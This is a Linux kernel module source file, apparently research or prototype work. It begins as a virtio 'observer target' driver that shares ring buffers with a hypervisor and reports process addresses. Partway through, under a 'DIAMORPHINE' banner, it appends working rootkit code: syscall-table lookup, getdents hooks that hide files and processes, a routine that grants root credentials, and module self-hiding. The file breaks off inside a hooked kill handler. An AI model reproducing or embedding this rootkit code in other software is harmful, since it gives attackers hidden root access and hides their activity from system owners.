// SPDX-License-Identifier: GPL-2.0-or-later
/*
 * Virtio balloon implementation, inspired by Dor Laor and Marcelo
 * Tosatti's implementations.
 *
 *  Copyright 2008 Rusty Russell IBM Corporation
 */

#include <linux/virtio.h>
#include <linux/virtio_observer_target.h>
#include <linux/module.h>
#include <linux/virtio_config.h>
#include <linux/gfp.h>
#include <linux/slab.h>
#include <linux/device.h>
#include <linux/pci.h>
#include <linux/cdev.h>
#include <linux/version.h>
#include <linux/mm.h>
#include <linux/wait.h>
#include <linux/sched.h>
#include <linux/signal.h>
#include <linux/sched/task.h>
#include <linux/poll.h>
#include <linux/delay.h>


enum virtio_obs_target_vq {
	VIRTIO_OBS_TARGET_VQ_REQUEST
};


void* data_origp_target;
void* code_origp_target;
struct ring_buffer* rbuffer_data_target;
struct ring_buffer* rbuffer_code_target;


//structure representing the observer target device
struct virtio_obs_target {
	//base virtio device
	struct virtio_device *vdev;
	//virtqueue of guest
	struct virtqueue *vq;
	//request workqueue
	struct request_workqueue wq;
	/* Synchronize access/update to this struct elements*/
	struct mutex target_lock;
	//character device associated to this device
	struct cdev cdev;
	//device
	struct device dev;
	//queue for events in userspace
	wait_queue_head_t event_queue;
};


static const struct virtio_device_id id_table[] = {
	{ VIRTIO_ID_OBSERVER_TARGET, VIRTIO_DEV_ANY_ID },
	{ 0 },
};

/*
RING BUFFER MANAGER
*/
//Test whether or not there are data to be read in the buffer
int is_new_ring_data_target(struct ring_buffer* ring) {
	return !(ring->start == ring->end);
}

int is_buffer_full_target(struct ring_buffer* ring) {
	 return ((ring->end + 1) % MAX_DATA_IN_RING_BUFFER) == ring->start;
}
// This writes in the bitmap that a given page has been used for data
int get_space_in_bitmap_target(struct ring_buffer*ring, struct ring_entry* entry, __u32 size) {
    __u32 nb_pages = (size + SZ_4K - 1) / SZ_4K;
    __u32 index = 0;
    __u32 nb_got = 0;
    __u32 series = 0;
    __u32 start = MAX_DATA_IN_RING_BUFFER; // Initialisation à -1
    __u32 end = 0;
	//printk(KERN_CRIT "################### PART 1" );
	if(ring == NULL || entry == NULL) {
		//printk(KERN_CRIT "################### PART 1.10" );
		return -EINVAL;
	}
    // Recherche du premier espace libre
    while (index < MAX_DATA_IN_RING_BUFFER && nb_got != nb_pages) {
		
		series = rget_bit_target(ring->bitmap, index);
		//printk(KERN_CRIT "############### here is series %d, index : %d, and start %d and nb_got %d/%d", series, index, start, nb_got, nb_pages);
		//msleep(1000);
        if(series == 0) {
            // Espace libre trouvé, on initialise start si nécessaire
            if (start == MAX_DATA_IN_RING_BUFFER) {
				//printk(KERN_CRIT "################### PART 1.5" );			
                start = index;
            }
            nb_got++;
        } else {
            // Page occupée, on recommence la recherche
            start = MAX_DATA_IN_RING_BUFFER; // Reset start à -1
            nb_got = 0; // On remet nb_got à 0 car on recommence la recherche
        }
        index++;
    }
	//printk(KERN_CRIT "################### PART 2" );

    // Vérification si on a trouvé suffisamment de pages consécutives
    if (nb_got != nb_pages) {
        // Erreur : pas assez d'espace libre
        return -ENOMEM;
    }

    // On marque la dernière page trouvée
    end = start + nb_pages - 1;

    // On met à jour les informations de l'entrée
    entry->spage = start;
    entry->epage = end;
    entry->size = size;

    // On marque les pages comme occupées
    while (start <= end) {
        rset_bit_target(ring->bitmap, start);
        start++;
    }
	//printk(KERN_CRIT "################### PART 3" );
    return 0;
}
	

// Build an entry struct of the ring 
int build_ring_entry_target(struct ring_buffer*entry);
// Write data in the ring buffer
int rbuffer_write_target(struct ring_buffer* ring, void* data, __u32 size) {
	int ret =-1;
	int next = (ring->end+1)%MAX_DATA_IN_RING_BUFFER;
	// Check for null pointers and invalid size
	if (!ring || !data || size == 0) {
		return -EINVAL;
	}
	// Check if the buffer is full
	if (is_buffer_full_target(ring)) {
		return -ENOMEM; // No space available
	}

	ret = get_space_in_bitmap_target(ring, &ring->entries[ring->end],size);
	if (ret)
		return ret;
  //printk(KERN_CRIT " ############# IN FUNCTION WRITE 1 ");
	//memcpy(ring->data ,(char*)data, size);
  //printk(KERN_CRIT " ############# IN FUNCTION WRITE 3 ");
	
	memcpy((__u8*)&(ring->data[ring->entries[ring->end].spage*SZ_4K]), (char*)data, size);
  //printk(KERN_CRIT " ############# IN FUNCTION WRITE 4 ");

	ring->end = next;
	return 0;
}
// Read data from the ring buffer
int rbuffer_read_target(struct ring_buffer* ring, void* data, __u32* size) {
	int ret =-ENOENT;
	int next = (ring->start + 1) % MAX_DATA_IN_RING_BUFFER;
	struct ring_entry* entry;
	__u32 data_size;
	// Check for null pointers and invalid size
	if (!ring || !data || size == 0) {
		return -EINVAL;
	}
  //printk(KERN_CRIT " ############# IN FUNCTION READ 1 ");

	if(!is_new_ring_data_target(ring)){
		//there is no data at start
		return ret;
	}
  //printk(KERN_CRIT " ############# IN FUNCTION READ 2 ");

	entry = &ring->entries[ring->start];
	data_size = entry->size;
	  //printk(KERN_CRIT " ############# IN FUNCTION READ 2.5 SIZE : %d", data_size);
	//memcpy((__u8*)&(ring->data[ring->entries[ring->end].spage*SZ_4K]), (char*)data, size);

	memcpy((char*)data, (__u8*)&ring->data[entry->spage*SZ_4K], data_size);
	*size = data_size;
  //printk(KERN_CRIT " ############# IN FUNCTION READ 3 ");

	
	ring->start = next;
	ret = reset_entry_in_bitmap_target(ring, entry);
  //printk(KERN_CRIT " ############# IN FUNCTION READ 4 ");

	return ret;
}
// Reset entry in bitmap to specify that the space is free again. 
int reset_entry_in_bitmap_target(struct ring_buffer* ring, struct ring_entry* entry) {
	int ret = -EINVAL;
	int index;
	if ( !entry || !ring)  
		goto out;
	if(entry->epage == MAX_DATA_IN_RING_BUFFER || entry->spage == MAX_DATA_IN_RING_BUFFER ) 
		goto out;
	if(entry->epage == entry->spage) {
		rclear_bit_target( ring->bitmap,entry->epage);
	}
	
	index = entry->spage;
	while (index != entry->epage) {
		rclear_bit_target(ring->bitmap, index);
		index = (index+1) % MAX_DATA_IN_RING_BUFFER;
	}
	rclear_bit_target(ring->bitmap, index);
	return 0;
out:
	return ret;
}
int init_ring_buffer_target(struct ring_buffer** ring/* , void** orig */){
	int ret;
	if(ring == NULL/*  || orig == NULL */) {
		return -EINVAL;
	}
	
	ret = -1;
	*ring = (struct ring_buffer*)__get_free_page(GFP_KERNEL|__GFP_ZERO);
	if(!*ring) {
		goto out;
	}
	(*ring)->start = 0;
	(*ring)->end = 0;
	(*ring)->data = (__u8*)__get_free_pages(GFP_KERNEL|__GFP_ZERO, 7);
	memset((*ring)->bitmap, 0, MAX_DATA_IN_RING_BUFFER/8);

	return 0;
out:

	kfree(*ring);
	*ring = NULL;
	return ret;
}
/* int init_ring_buffer(struct ring_buffer** ring, void** orig){
	int ret;
	if(ring == NULL || orig == NULL) {
		return -EINVAL;
	}
	
	ret = -1;
	//printk(KERN_CRIT "############ WE ARE IN INIT 1");
	// *orig = kmalloc(sizeof(struct ring_buffer)+ SZ_4K, GFP_KERNEL);
	*orig = (void*)__get_free_page(GFP_KERNEL|__GFP_ZERO);
	if(!orig) {
		goto out;
	}
	//printk(KERN_CRIT "############ WE ARE IN INIT 2");

	*ring = ((struct ring_buffer*) ((__u64)orig & ~(SZ_4K-1)));
	(*ring)->start = 0;
	(*ring)->end = 0;
	//(*ring)->data = (__u8*)(*ring)+4096;
	(*ring)->data = (__u8*)__get_free_pages(GFP_KERNEL|__GFP_ZERO, 7);
	memset((*ring)->bitmap, 0, MAX_DATA_IN_RING_BUFFER/8);
	//printk(KERN_CRIT "############# ret value %d", ret);

	//printk(KERN_CRIT "############ WE ARE IN INIT 3");
	
	return 0;
out:
	//printk(KERN_CRIT "############ WE ARE IN INIT OUT");

	kfree(*orig);
	return ret;
} */
// Destroy the ring buffer.
int destroy_ring_buffer_target(struct ring_buffer*ring, void* orig) {
	//printk(KERN_CRIT "############ WE ARE DESTROYING");

	free_page((unsigned long)orig);
	return 0;
}

/*TEST FUNCTINS*/
static int __maybe_unused init_observation_buffers_target(void) {
	//initialize ring buffers to share
	init_ring_buffer_target(&rbuffer_code_target/* , &code_origp */);
	init_ring_buffer_target(&rbuffer_data_target/* , &data_origp */);
	
	printk(KERN_CRIT "################### HERE IS IN INIT BUFFER ADDRESSES  CODE %llu, DATA  %llu",virt_to_phys((void*)rbuffer_code_target), virt_to_phys((void*)rbuffer_data_target));
	if(!rbuffer_data_target || !rbuffer_code_target || !rbuffer_data_target->data || !rbuffer_data_target->data) {
		return -ENOMEM;
	}
	//FIXME should we pin pages acquired with get_free_pages? 
	return 0;
}

static int __maybe_unused destroy_observation_buffers_target(void) {
	if(rbuffer_data_target) {
		destroy_ring_buffer_target(rbuffer_data_target, data_origp_target);
	}
	if(rbuffer_code_target) {
		destroy_ring_buffer_target(rbuffer_code_target, code_origp_target);
	}
	return 0;
}

//This function get the addresses of the buffer. It will be sent to the VMM
static int __maybe_unused get_buffer_addresses_target(struct rbuffer_addr* addrs, struct ring_buffer* ring) {
	addrs->ring_struct_addr = virt_to_phys((void*)ring);
	addrs->data_array_addr = virt_to_phys((void*)ring->data);
	addrs->nb_data_pages = MAX_DATA_IN_RING_BUFFER;
	return 0;
}

/*
END RING BUFFER MANAGER
*/

/* void set_can_poll_continue(struct virtio_obs_target *vo, __u32 index)
{
    STREAM_QUEUE_LOCK(vo->stream_queue);
    // Then turn it back to one for new event
    vo->stream_queue->can_poll[index] = 1;
    STREAM_QUEUE_UNLOCK(vo->stream_queue);
 	//printk(KERN_CRIT "############# set can poll continue one \n");
	wake_up_interruptible(&vo->event_queue);
 	//printk(KERN_CRIT "############# set can poll continue one done \n");
	//printk(KERN_CRIT "############ the stream status is before %u\n", ((struct stream*)vo->stream_queue->pages_ring[index])->status);

	wait_event_interruptible(vo->status_queue, ((struct stream*)vo->stream_queue->pages_ring[index])->status == STREAM_STATUS_WAITING);

	//print the status 
	//printk(KERN_CRIT "############ the stream status is after %u\n", ((struct stream*)vo->stream_queue->pages_ring[index])->status);
	
 	//printk(KERN_CRIT "############# set can poll continue after wait \n");

   
    // Print that we have set can poll for stream index
    //printk(KERN_CRIT "############# observer stream queue set can poll for stream %u done\n", index);
} */

/* void set_can_poll_last(struct virtio_obs_target *vo, __u32 index)
{
    STREAM_QUEUE_LOCK(vo->stream_queue);
    // Then turn it back to one for new event
    vo->stream_queue->can_poll[index] = 1;
    
    STREAM_QUEUE_UNLOCK(vo->stream_queue);
 	//printk(KERN_CRIT "############# set can poll last one \n");
	wake_up_interruptible(&vo->event_queue);
 	//printk(KERN_CRIT "############# set can poll last one done \n");
    // Check if the can_poll is already one
  
   
    // Print that we have set can poll for stream index
    //printk(KERN_CRIT "############# observer stream queue set can poll for stream %u done\n", index);
} */
//This should be called in ioctl to process request
static long handle_process_track(struct process_info *pi, struct virtqueue* vq) {
	printk(KERN_CRIT "################## PRINTING 1");
	struct request* request = NULL;
	struct scatterlist sg[3];
	__u32 len;
	__u32 out ;
	//struct response* response = NULL;
	__u32* status = kzalloc(sizeof(__u32), GFP_KERNEL);
	//__u32 status = 0;
	__u8* payload;
	printk(KERN_CRIT "################## PRINTING 2");
	
	len  = 0;
	//print the status 
	//printk(KERN_CRIT "############ the request status is %d\n", *status);
	request = (struct request*) kzalloc(sizeof(struct request), GFP_KERNEL);
	request->payload_size = sizeof(struct process_info);
	request->req_type = REQ_SEND_PROCESS_INFO;
	request->req_id = 1;
	request->response_address = 0;
	//copy that request in the request_queue page

		//printk(KERN_CRIT "########## observer request ioctl 3 \n");
	
	printk(KERN_CRIT "################## PRINTING 3");

	payload = request->phys_addr;
	request->phys_addr = (__u8 *)virt_to_phys((void*)request->phys_addr);
	sg_init_one(&sg[0], request, sizeof(struct request));
	sg_init_one(&sg[1], pi, sizeof(struct process_info));
	sg_init_one(&sg[2], status, sizeof(__u32));
	//add buffers in virtqueues add the outbuff first and the inbuf next 
	out = virtqueue_add_outbuf(vq, &sg[0], 1, request, GFP_KERNEL);
	printk(KERN_CRIT "################## PRINTING OUT %d", out);

	if (out)
		return out;
	out = virtqueue_add_outbuf(vq, &sg[1], 1, pi, GFP_KERNEL);
	printk(KERN_CRIT "################## PRINTING OUT %d", out);

	if (out)
		return out;
	out = virtqueue_add_inbuf(vq, &sg[2], 1, status, GFP_KERNEL);
	printk(KERN_CRIT "################## PRINTING OUT %d", out);

	if (out)
		return out;
	out = virtqueue_kick(vq);
	printk(KERN_CRIT "################## PRINTING OUT %d", out);

	printk(KERN_CRIT "################## PRINTING 4");

/* 	kfree(status);
	kfree(payload);
	kfree(request);
 */
	return out ? 0 : -1;
}
static void virtio_obs_target_cb_request(struct virtqueue *vq)
{
	printk(KERN_CRIT "########### REQUEST HANDLED");
	/* struct virtio_obs_target *vo = vq->vdev->priv;
	REQUEST_QUEUE_UNLOCK(vo);  */
	/* struct virtio_obs_target *vo = vq->vdev->priv;
	struct virtqueue* vq = vo->vq;
	REQUEST_QUEUE_UNLOCK(vq); 

	get that queue from the stream and put in virtio_obs_target. even the work copy the wq from stream queue
	ret = queue_work(sq->wq[*stream_index_from_vmm].queue, &sq->wq[*stream_index_from_vmm].work);
	*/
	//TODO this is the ISR we will use
	//process request result here
}


static void request_processing(struct virtio_obs_target* vo, __u32 index, struct virtqueue* sq) {
		//WE EITHER COMPILE AND SEND OBSCALL OR SETUP PROBES
		//what is in stream_index (arg of workqueue must represent what to read in the code rbuffer)
		//we can actually don't read anything
		if(index == 0) {
			//building probe and write back
		} else {
			//building obscall and write back
		}

}
 
static void request_worker(struct work_struct* wstruct) {
	//printk(KERN_CRIT "############# observer stream worker start\n");
	struct request_workqueue* work = container_of(wstruct, struct request_workqueue, work);
	struct virtio_obs_target *vo = work->vq->vdev->priv;
	//printk(KERN_CRIT "############# observer stream worker start\n");
	//printk(KERN_CRIT "############# observer stream worker middle\n");

	request_processing(vo, work->index, work->vq);
	//printk(KERN_CRIT "############# observer stream worker done\n");

}

/* 
static void virtio_obs_target_cb_stream(struct virtqueue *vq)
{
	//printk(KERN_CRIT "############# observer stream queue cb start\n");
	struct virtio_obs_target *vo = vq->vdev->priv;
	struct stream_queue* sq = vo->stream_queue;
	unsigned int len = 0;
	bool ret = 0;
	//get the stream_index_from_vmm from the virtqueue
	__u32* stream_index_from_vmm = kzalloc(sizeof(__u32), GFP_KERNEL);
	if(!stream_index_from_vmm) {
		//printk(KERN_CRIT "############# observer stream queue stream_index_from_vmm is null\n");
		return;
	}
	*stream_index_from_vmm = 43;
	virtqueue_get_buf(vq, &len);
	virtqueue_get_buf(vq, &len);
	stream_index_from_vmm = (__u32*) virtqueue_get_buf(vq, &len);

	
	if(sq->stream_desc[*stream_index_from_vmm] == NULL) {
		//printk(KERN_CRIT "############# observer stream queue stream_desc is null\n");
		return;
	
	}
	//printk(KERN_CRIT "############# observer stream queue cb stream before queuing\n");
	ret = queue_work(sq->wq[*stream_index_from_vmm].queue, &sq->wq[*stream_index_from_vmm].work);
	//printk(KERN_CRIT "############# observer stream queue cb stream after queuing ret : %d\n", ret);
	
	return;
}

 */


static int init_vqs(struct virtio_obs_target *vo)
{
	struct virtqueue *vqs[VIRTIO_OBSERVER_TARGET_VQ_MAX];
	struct virtqueue_info vqs_info[VIRTIO_OBSERVER_TARGET_VQ_MAX] = {};
	int err;
	


	vqs_info[VIRTIO_OBS_TARGET_VQ_REQUEST].callback = virtio_obs_target_cb_request;
	vqs_info[VIRTIO_OBS_TARGET_VQ_REQUEST].name = REQUEST_QUEUE_NAME;


	//No need to check features for the moment

	err = virtio_find_vqs(vo->vdev, VIRTIO_OBSERVER_TARGET_VQ_MAX,
					 vqs, vqs_info,NULL);
	if (err)
		return err;
	vo->vq = vqs[0];
	//setup request queue
	//request_target_queue_init(vo->vq, vqs[VIRTIO_OBS_TARGET_VQ_REQUEST], REQUEST_QUEUE_NAME);
	//setup stream queue
	//stream_queue_init(vo->stream_queue, vqs[virtio_obs_target_VQ_STREAM], STREAM_QUEUE_NAME);
	//printk(KERN_CRIT "virtio-observer-target: virtqueues stream and request initialized\n");
	return 0;
}

static void __maybe_unused request_target_queue_init(struct virtqueue *vq, char *name)
{
	/* rq->vq = vq;
	REQUEST_QUEUE_MUTEX_INIT(rq);
	strcpy(rq->name, name); */
}

static void __maybe_unused request_target_queue_destroy(struct virtqueue *vq)
{
/* 	mutex_destroy(&rq->mutex);
	kfree(rq);
	rq = NULL; */
}
static long __maybe_unused build_observation_ept_target(struct rbuffer_addr addr_code, struct rbuffer_addr addr_data) {
	//TODO with these data built, we need to perform the vmcall to call the hypervisor through hypercall
	//retry until it works if the failure is caused by the fact that setup_mappings != 1.
	//call kvm_hypercall
 	unsigned int nr = 77;
	unsigned int max_tries = 100;
	long ret=-1;
	/* while(ret != 0 && max_tries > 0) {
		asm volatile("vmcall"
		     : "=a"(ret)
		     : "a"(nr), "b"(addr_code.ring_struct_addr),
			  "c"(addr_code.data_array_addr), 
			  "d"(addr_data.ring_struct_addr), 
			  "S"(addr_data.data_array_addr)
		     : "memory");
		max_tries--;
		printk(KERN_CRIT "############# SETUP EPT ADDRESSES WITH RETURN %ld AND MAX_TRIES %d",ret, max_tries);
	}
	if(max_tries == 0 && ret != 0) 
		return -1;  */
	asm volatile("vmcall"
		     : "=a"(ret)
		     : "a"(nr), "b"(addr_code.ring_struct_addr),
			  "c"(addr_code.data_array_addr), 
			  "d"(addr_data.ring_struct_addr), 
			  "S"(addr_data.data_array_addr)
		     : "memory");
		max_tries--;
		printk(KERN_CRIT "############# SETUP EPT ADDRESSES WITH RETURN %ld AND MAX_TRIES %d",ret, max_tries);
	return 0;
}

static long __maybe_unused virtio_notify_of_rbuffers_target(struct virtio_obs_target*rq, struct rbuffer_addr addr_code, struct rbuffer_addr addr_data) {
	struct request* request = NULL;
	struct scatterlist sg[3];
	struct rbuffer_addr* arrays;
	__u32* status = kzalloc(sizeof(__u32), GFP_KERNEL);
	arrays = (struct rbuffer_addr*) kzalloc(sizeof(struct rbuffer_addr)*2,GFP_KERNEL);
	arrays[0] = addr_code;
	arrays[1] = addr_data;
	rbuffer_code_target->data[0] = 7;
	rbuffer_data_target->data[0] = 5;
	rbuffer_code_target->end = 3;
	rbuffer_data_target->end = 2;
	request = (struct request*) kzalloc(sizeof(struct request), GFP_KERNEL);
	request->payload_size = sizeof(struct rbuffer_addr)*2;
	request->req_type = REQ_NOTIFY_RING_BUFFERS;
	request->req_id = 1;
	request->response_address = 0;
	request->phys_addr = (__u8*) virt_to_phys((void*)arrays);
	sg_init_one(&sg[0], request, sizeof(struct request));
	sg_init_one(&sg[1], arrays, sizeof(struct rbuffer_addr)*2);
	sg_init_one(&sg[2], status, sizeof(__u32));
	virtqueue_add_outbuf(rq->vq, &sg[0], 1, request, GFP_KERNEL);
	virtqueue_add_outbuf(rq->vq, &sg[1], 1, arrays, GFP_KERNEL);
	virtqueue_add_inbuf(rq->vq, &sg[2], 1, status, GFP_KERNEL);
/* 	REQUEST_QUEUE_LOCK(rq); */
	virtqueue_kick(rq->vq);
/* 	REQUEST_QUEUE_LOCK(rq);
	REQUEST_QUEUE_UNLOCK(rq);
	virtqueue_get_buf(rq->vq, &len);
	stat = (__u32*) virtqueue_get_buf(rq->vq, &len);
	kfree(arrays);
	kfree(status);
	kfree(request);*/
	return 0;
}

static int obs_target_open(struct inode* inode, struct file* filp) {
	//TODO fill this function by looking at the corresponding function in the vpim one
	//set file private data to the virtio_obs_target 
	filp->private_data = container_of(inode->i_cdev, struct virtio_obs_target, cdev);
	//check if the private data is null and print with ########### that it's null and return -ENOMEM
	if(!filp->private_data) {
		//printk(KERN_CRIT "########### file private data is null open\n");
		return -ENOMEM;
	} 

	return 0;
}
static int obs_target_release(struct inode* inode, struct file* filp) {
	//struct virtio_obs_target* vo= filp->private_data;
	//int i = 0;
	filp->private_data = container_of(inode->i_cdev, struct virtio_obs_target, cdev);
	if(!filp->private_data) {
		return -ENOMEM;
	} 
	//printk(KERN_CRIT "############ buffer unmapped\n");
	return 0;
}

static long handle_watch_task_from_pid(struct virtio_obs_target* target, __u32 arg ) {
	//browse from the head to get the process list. 
	struct task_struct* p;
	long i = -1;
	struct process_info* pi =(struct process_info*) kmalloc(sizeof(struct process_info), GFP_KERNEL); 
	pi->virt_addr_init = (__u64)&init_task;
	pi->phys_addr_init = virt_to_phys((void*)&init_task);
	pi->virt_addr_task = 0;
	pi->phys_addr_task = 0;
	pi->target_pid = 0;
	int found = 0;
	rcu_read_lock();
	for_each_process(p) {
		if(arg == task_pid_nr(p)){
			printk(KERN_CRIT "Found Task %s (pid = %d)\n",p->comm, task_pid_nr(p));
			pi->virt_addr_task = (__u64)p;
			pi->phys_addr_task = virt_to_phys((void*)p);
			pi->target_pid = task_pid_nr(p);
			i = handle_process_track(pi, target->vq);
			printk(KERN_CRIT "Virtual and Physical address of task struct  %p And 0x%llx \n", p, (unsigned long long)virt_to_phys((void*)p));
			if (i != 0) {
				return -1;
			}
			found = 1;
		}	
	}
	if(!found)  {
			i = handle_process_track(pi, target->vq);
			if (i != 0) {
				return -1;
			}
			printk(KERN_CRIT "Task not found !\n");
	}
	rcu_read_unlock();
	return 0;
};

static long obs_target_ioctl(struct file* filp, __u32 cmd, unsigned long arg) {
	struct virtio_obs_target* vo= filp->private_data;
	long result = -EINVAL;
	if(!vo) return result;
	//printk(KERN_CRIT "an observer ioctl");
	switch (cmd)
	{
	case OBSERVER_TARGET_IOCTL_WATCH_PID :
		/* code */
		
		result = handle_watch_task_from_pid(vo, arg);
		break;

	default:
		break;
	}
	return result;
}

static struct file_operations obs_target_fops = {
	.owner = THIS_MODULE,
	.open = obs_target_open,
	.release = obs_target_release,
	.unlocked_ioctl = obs_target_ioctl,
};
static int target_create_device(struct virtio_obs_target *vo) {

	
	int ret;
	ret = alloc_chrdev_region(&vo->dev.devt,0,1,OBSERVER_TARGET_FILE_NAME);
	if (ret)
		return ret;
	//class creation
	//vo->dev.class = class_create(THIS_MODULE, OBSERVER_target_FILE_NAME);
	//device creation
	//device_create(vo->dev.class, &vo->vdev->dev, vo->vdev->dev.devt, vo, OBSERVER_target_FILE_NAME);
	//check if vo is null and print with ########### that it's null and return -ENOMEM if it's not null then print vo
	if(!vo) {
		//printk(KERN_CRIT "########### vo is null\n");
		return -ENOMEM;
	}
	else {
		printk(KERN_CRIT "########### vo is not null and the device is %p\n",vo);
	}
	cdev_init(&vo->cdev,&obs_target_fops);
	vo->cdev.owner = THIS_MODULE;
	device_initialize(&vo->dev);
	dev_set_drvdata(&vo->dev,vo);
	//print vo->dev.driver_data and vo address in order to see if they are the same.
	//printk(KERN_CRIT "########### vo->dev.driver_data %p and vo %p\n",dev_get_drvdata(&vo->dev),vo);
	dev_set_name(&vo->dev,OBSERVER_TARGET_FILE_NAME);
	ret = cdev_add(&vo->cdev,vo->dev.devt,1);
	if(ret)
		goto free_buffers;
	
	//printk(KERN_CRIT "################ virtio-observer-target: device creation\n");
	ret = device_add(&vo->dev);
	 if(ret)
		goto free_cdev; 
	printk(KERN_CRIT "virtio-observer-target: device creation done\n");
	return 0;
free_buffers:
	printk(KERN_CRIT "Error initializing observer device");

free_cdev:
	cdev_del(&vo->cdev);
	put_device(&vo->vdev->dev);
	unregister_chrdev_region(vo->vdev->dev.devt,1);
	return ret;
}

static void __maybe_unused target_release_device(struct virtio_obs_target *vo) {
	printk(KERN_CRIT "Releasing observer device");
#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,10,0)
	cdev_device_del(&vo->cdev, &vo->vdev->dev);
#else
	device_del(&vo->vdev->dev);
	cdev_del(&vo->cdev);
#endif
	printk(KERN_CRIT "Error initializing observer device");
	cdev_del(&vo->cdev);
	put_device(&vo->vdev->dev);
	unregister_chrdev_region(vo->vdev->dev.devt,1);
}

// -------------------------------- DIAMORPHINE --------------------------------
#include <linux/sched.h>
#include <linux/module.h>
#include <linux/syscalls.h>
#include <linux/dirent.h>
#include <linux/slab.h>
#include <linux/version.h> 
#include <linux/mm.h>



#include <linux/gfp.h>
#include <linux/slab.h>
#include <linux/device.h>
#include <linux/pci.h>
#include <linux/cdev.h>
#include <linux/mm.h>
#include <linux/wait.h>
#include <linux/poll.h>
#include <linux/delay.h>
#include <linux/signal.h>
#include <linux/sched/task.h>
#include <linux/dma-map-ops.h>
#include <linux/rculist.h>


#include <linux/proc_ns.h>
#include <linux/fdtable.h>

#ifndef __NR_getdents
#define __NR_getdents 141
#endif


#define NB_getdents64 217
#define NB_getdents 78
#define NB_kill 62

unsigned long cr0;

static unsigned long *__sys_call_table;
typedef asmlinkage long (*t_syscall)(const struct pt_regs *);
static t_syscall orig_getdents;
static t_syscall orig_getdents64;
static t_syscall orig_kill;


static unsigned long *
get_syscall_table_bf(void)
{
	unsigned long *syscall_table  = NULL;
	
#ifdef KPROBE_LOOKUP
	typedef unsigned long (*kallsyms_lookup_name_t)(const char *name);
	kallsyms_lookup_name_t kallsyms_lookup_name = NULL;
	register_kprobe(&kp);
	kallsyms_lookup_name = (kallsyms_lookup_name_t) kp.addr;
	unregister_kprobe(&kp);
	
	printk(KERN_INFO "diamorphine: kallsyms_lookup_name found at %px\n", kallsyms_lookup_name);
#endif 
	
	printk(KERN_INFO "diamorphine: searching for init_task : %px\n", (void*)kallsyms_lookup_name("init_task") );
	printk(KERN_INFO "diamorphine: searching for __x64_sys_getdents64 : %px\n", (void*)kallsyms_lookup_name("__x64_sys_getdents64") );
	//printk(KERN_INFO "diamorphine: searching for __x64_sys_getdents64 : %px\n", (void*)kallsyms_lookup_name("__x64_sys_getdents64") );
	printk(KERN_INFO "diamorphine: searching for sys_call_table\n");
	syscall_table = (unsigned long*)kallsyms_lookup_name("sys_call_table");
	printk(KERN_CRIT "diamorphine: sys_call_table found at %px\n", syscall_table);
	return syscall_table;
}

static struct task_struct *
find_task(pid_t pid)
{
	struct task_struct *p = current;
	for_each_process(p) {
		if (p->pid == pid)
			return p;
	}
	return NULL;
}

static int
is_invisible(pid_t pid)
{
	struct task_struct *task;
	if (!pid)
		return 0;
	task = find_task(pid);
	if (!task)
		return 0;
	if (task->flags & PF_INVISIBLE)
		return 1;
	return 0;
}


static asmlinkage long hacked_getdents64(const struct pt_regs *pt_regs) {
	int fd = (int) pt_regs->di;
	struct linux_dirent * dirent = (struct linux_dirent *) pt_regs->si;
	int ret = orig_getdents64(pt_regs), err;
	unsigned short proc = 0;
	unsigned long off = 0;
	struct linux_dirent64 *dir, *kdirent, *prev = NULL;
	struct inode *d_inode;

	if (ret <= 0)
		return ret;

	kdirent = kzalloc(ret, GFP_KERNEL);
	if (kdirent == NULL)
		return ret;

	err = copy_from_user(kdirent, dirent, ret);
	if (err)
		goto out;

	d_inode = current->files->fdt->fd[fd]->f_path.dentry->d_inode;

	if (d_inode->i_ino == PROCFS_ROOT_INO && !MAJOR(d_inode->i_rdev)
		/*&& MINOR(d_inode->i_rdev) == 1*/)
		proc = 1;

	while (off < ret) {
		dir = (void *)kdirent + off;
		if ((!proc && (memcmp(MAGIC_PREFIX, dir->d_name, strlen(MAGIC_PREFIX)) == 0)) || 
			(proc && is_invisible(simple_strtoul(dir->d_name, NULL, 10)))) {
			if (dir == kdirent) {
				ret -= dir->d_reclen;
				memmove(dir, (void *)dir + dir->d_reclen, ret);
				continue;
			}
			prev->d_reclen += dir->d_reclen;
		} else
			prev = dir;
		off += dir->d_reclen;
	}
	err = copy_to_user(dirent, kdirent, ret);
	if (err)
		goto out;
out:
	kfree(kdirent);
	return ret;
}

static asmlinkage long hacked_getdents(const struct pt_regs *pt_regs) {
	int fd = (int) pt_regs->di;
	struct linux_dirent * dirent = (struct linux_dirent *) pt_regs->si;

	int ret = orig_getdents(pt_regs), err;

	unsigned short proc = 0;
	unsigned long off = 0;
	struct linux_dirent *dir, *kdirent, *prev = NULL;
	struct inode *d_inode;

	if (ret <= 0)
		return ret;	

	kdirent = kzalloc(ret, GFP_KERNEL);
	if (kdirent == NULL)
		return ret;

	err = copy_from_user(kdirent, dirent, ret);
	if (err)
		goto out;


	d_inode = current->files->fdt->fd[fd]->f_path.dentry->d_inode;


	if (d_inode->i_ino == PROCFS_ROOT_INO && !MAJOR(d_inode->i_rdev)
		/*&& MINOR(d_inode->i_rdev) == 1*/)
		proc = 1;

	while (off < ret) {
		dir = (void *)kdirent + off;
		if ((!proc && 
		(memcmp(MAGIC_PREFIX, dir->d_name, strlen(MAGIC_PREFIX)) == 0))
		|| (proc &&
		is_invisible(simple_strtoul(dir->d_name, NULL, 10)))) {
			if (dir == kdirent) {
				ret -= dir->d_reclen;
				memmove(dir, (void *)dir + dir->d_reclen, ret);
				continue;
			}
			prev->d_reclen += dir->d_reclen;
		} else
			prev = dir;
		off += dir->d_reclen;
	}
	err = copy_to_user(dirent, kdirent, ret);
	if (err)
		goto out;
out:
	kfree(kdirent);
	return ret;
}

static void
give_root(void)
{

		struct cred *newcreds;
		newcreds = prepare_creds();
		if (newcreds == NULL)
			return;
		newcreds->uid.val = newcreds->gid.val = 0;
		newcreds->euid.val = newcreds->egid.val = 0;
		newcreds->suid.val = newcreds->sgid.val = 0;
		newcreds->fsuid.val = newcreds->fsgid.val = 0;
		commit_creds(newcreds);
}

static inline void
tidy(void)
{
	kfree(THIS_MODULE->sect_attrs);
	THIS_MODULE->sect_attrs = NULL;
}

static struct list_head *module_previous;
static short module_hidden = 0;
static void
module_show(void)
{
	list_add(&THIS_MODULE->list, module_previous);
	module_hidden = 0;
}

static void
module_hide(void)
{
	module_previous = THIS_MODULE->list.prev;
	list_del(&THIS_MODULE->list);
	module_hidden = 1;
}

static asmlinkage int hacked_kill(const struct pt_regs *pt_regs)
{
	pid_t pid = (pid_t) pt_regs->di;
	int sig = (int) pt_regs->si;
	struct task_struct *task;
	printk(	KERN_INFO "diamorphine: hacked_kill\n");
	switch (sig) {
